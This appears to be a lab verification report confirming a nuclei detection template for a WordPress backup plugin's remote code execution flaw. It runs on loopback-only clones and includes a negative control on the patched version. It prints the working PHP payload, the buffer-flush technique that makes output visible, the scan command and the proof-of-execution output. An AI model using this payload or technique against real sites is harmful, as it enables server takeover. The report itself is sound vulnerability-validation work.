# VERIFY rev.2 — CVE-2023-6553 derived impact payload (D-103), re-run after the flush+terminate fix

> Follow-up to `VERIFY-6553-impact-2026-11-20.md` (rev.1 = 0-byte body, BLOCKED).
> **No decision changed, no frozen artifact edited, nothing committed.**
> Run window: 2026-11-20T01:37:56Z–01:40:19Z (UTC; scanner local UTC+7). Loopback only.
> One POST per case, one hard-coded `id`, no other command, no file write.

## 0. Verdict

**CONFIRMED — `amh` and `s8k` now produce `impact_confirmed` (+2 TP).** Both return `200` with the
exact body `uid=33(www-data) gid=33(www-data) groups=33(www-data)\n`; the regex matcher fires on both
(nuclei `matched:1`, `matcher-status: true`). `24w` (1.3.8 fixed) stays no-match (`200` +
`Incorrect parameters.`, 21 B) — the patch still blocks the chain.

The rev.1 blocker was the endpoint's `ob_end_clean()` discarding the buffer; the new 39-byte payload
`<?php ob_end_flush();system("id");die?>` flushes the buffer and terminates **before** the endpoint
reaches that line, and the Apache/mod_php SAPI does deliver the flushed output.

## 1. Sync verification (scanner `walkzz@192.168.153.136:/home/walkzz/armu`)

Pre-sync backup (rev.1 state): `/home/walkzz/pre-sync-backup-d103-rev2/` (4 files + before/after sha lists).

| file | before (rev.1) | after (scanner) | == workspace | expected |
|---|---|---|---|---|
| `derived/CVE-2023-6553-impact.yaml` (13 235 B) | `76c5f056…` | **`c702fc6b780b9122157209dd86ae94efc2e74c8208222c01eaea783517a0b083`** | ✅ | `c702fc6b…` ✅ |
| `config/nuclei-template-catalog.json` | `481b9d80…` | **`55a40c56e82e838e460c16209d66a2a519950b41c4a4d0505678e82bec7f9038`** | ✅ | `55a40c56…` ✅ |
| `config/evidence-contracts-nuclei.json` | `b63eb00b…` | **`49590062ea3a9dda3fcc3c425bace58a4010df743fb6a696c5dd54323586440c`** | ✅ | `49590062…` ✅ |
| `runtime/policy.py` | `ba44d9d3…` | **`a2824e6613a0c30d647044f5da3cd4978cd8422dd445ddd2bb35836806b54919`** | ✅ | `a2824e66…` ✅ |
| `runtime/nuclei_matchers.py` | `9f7f6036…` | `9f7f6036…` (unchanged, re-hashed) | ✅ | unchanged ✅ |
| `runtime/nuclei_execution.py` | `7f70d57c…` | `7f70d57c…` (unchanged, re-hashed) | ✅ | unchanged ✅ |

Chain check: `Content-Dir` header line = **7 725 B** (+13 B name, observed wire line 7 739 incl. CR)
= below Apache `LimitRequestFieldSize` 8190 (no directive override in `/etc/apache2`).
nuclei loaded exactly 1 template; raw: `rev2/artifacts/sync/{before,after}-sha256.txt`.

## 2. Per-case results (raw nuclei, explicit `-t`, `-dr` = no redirect follow)

```
/home/walkzz/nuclei-pinned/nuclei -u "http://case-<token>.lab.test:18080" \
  -t /home/walkzz/armu/experiments/methods/nuclei/templates/derived/CVE-2023-6553-impact.yaml \
  -j -nc -duc -dr -timeout 30 -sresp -srd <out>/rr -o <out>/nuclei.jsonl
```

| token | case | match | status | exact body | `uid=` present? | file written |
|---|---|---|---|---|---|---|
| `amh` | 6553__1_3_7_active (Applicable) | **YES** (`matched:1`, `matcher-status:true`) | `200` | `uid=33(www-data) gid=33(www-data) groups=33(www-data)\n` (54 B) | **YES** | **no** |
| `s8k` | 6553__1_3_7_inactive (Applicable) | **YES** (`matched:1`, `matcher-status:true`) | `200` | `uid=33(www-data) gid=33(www-data) groups=33(www-data)\n` (54 B) | **YES** | **no** |
| `24w` | 6553__1_3_8_active_fixed (Not Applicable) | no (`matched:0`) — expected | `200` | `Incorrect parameters.\n` (21 B, `Content-Length: 21`) | no | **no** |

Extra facts from the captures:

- `uid=33(www-data)` = the plugin runs as `www-data` in the clone; the whole `id` line (uid + gid +
  groups) is delivered, nothing else — no `includes/bypasser.php` suffix, because `die` aborts before
  the `?>` tail is emitted.
- Apache `%O` (header+body): `amh` `200 328`, `s8k` `200 328` (rev.1: `288`), `24w` `200 195`.
  328 ≈ headers + a 65-byte gzip stream of the 54-byte body ⇒ the bytes really left the server.
- Raw: `rev2/artifacts/nuclei/<token>/{stdout.txt,stderr.txt,nuclei.jsonl,rr/http/*}`.

## 3. SAPI question (item 4): did Apache/mod_php flush?

**Yes — measured on the deployment, not inferred.** Three independent signals from the same request:

1. **Body present over HTTP** (54 B `uid=` line) with `Transfer-Encoding: chunked`, i.e. the SAPI sent
   the flushed bytes and mod_deflate compressed them (Apache logged 328 B, not the rev.1 288 B of an
   empty body).
2. **The endpoint's post-include error is gone.** In rev.1 every 1.3.7 request logged
   `[php:notice] … Class "BMI\Plugin\Heart\BMI_Backup_Heart" not found … backup-heart.php:119`.
   In rev.2 that notice is **absent** on amh/s8k — `die` terminated the script inside the include, so
   `:119` and the endpoint's `ob_end_clean()` at `:159` were never reached. (The only remaining log
   lines are the pre-existing `Undefined array key "content-*"` warnings from `:53–:65`, which happen
   before buffering and do not affect the result.)
3. **`ob_end_flush()` did not error** — no `Notice: ob_end_flush(): Failed to delete buffer` in either
   clone, so at that point the endpoint's buffer (opened at `:112`) was the active one and was flushed.

`24w` (1.3.8) never reaches the include: `filterChainFix()` dies at `strlen > 256` → 21-byte body, no
`uid=`; this is the intended patch behaviour and the negative control.

## 4. State-changing check (still false)

Before/after `find` snapshots (`%T@ %s %p`) of `/var/www/html/wp-content`, `/var/www/html` (maxdepth 1)
and `/tmp` in `armu-amh`, `armu-s8k`, `armu-24w` (01:37:56Z → 01:40:18Z):

**Diff = only the header timestamp line** ⇒ no file added/removed/resized in any clone.
`state_changing=false` remains accurate for this template (file-less `php://temp`, 54 B of output,
no spill).

## 5. What this changes for D-103 (report only)

- The derived template now supplies exactly what the contract anticipated: affected `id` match on both
  affected cases **and** a no-match on the fixed control. That is the "real control capture" the
  contract text named as the condition for `validation_status=pending` → `verified`
  (`nuclei_2023_6553`). **Promoting it is a decision for the researcher/engineer, not taken here** —
  and it is one run per case (n=1), so if a second confirmation run is wanted it should be recorded
  as such.
- Expected effect from D-103 (amh + s8k → `impact_confirmed` → Applicable) is now **reachable**;
  whether it becomes +2 TP in a scored run depends on the G7 status and the re-freeze, which were not
  touched here.
- Note for the re-freeze: the template sha changed (`76c5f056…` → `c702fc6b…`), and so did the
  catalog / contract / policy pins — the manifest builder's pins must be updated to these four values.
  The stock `CVE-2023-6553.yaml` remains untouched.

## 6. Artifacts

| path | content |
|---|---|
| `rev2/artifacts/sync/{before,after}-sha256.txt` | scanner-side hashes before/after the rev.2 sync |
| `rev2/artifacts/nuclei/<token>/nuclei.jsonl` | findings: amh 1, s8k 1, 24w 0 |
| `rev2/artifacts/nuclei/<token>/rr/http/*` | full request/response dumps (request line 7 739 B header; response with the `uid=` body) |
| `rev2/artifacts/nuclei/<token>/{stdout,stderr}.txt` | nuclei console (`1 matches found` / `No results found`) |
| `rev2/artifacts/lab/{before,after}-<token>.txt` | filesystem state snapshots |
| `rev2/artifacts/lab/dockerlog-<token>.txt` | PHP warnings + Apache `%O` byte counts for this request |
| `rev2/SHA256SUMS` | hashes of all rev.2 artifacts (23 files) |

Left in place: scanner `/home/walkzz/pre-sync-backup-d103-rev2/`, `/tmp/d103-nuclei-rev2/`; lab
`~/d103-6553-verify/rev2/`. Lab stacks untouched (`armu-*` still up, loopback-only).
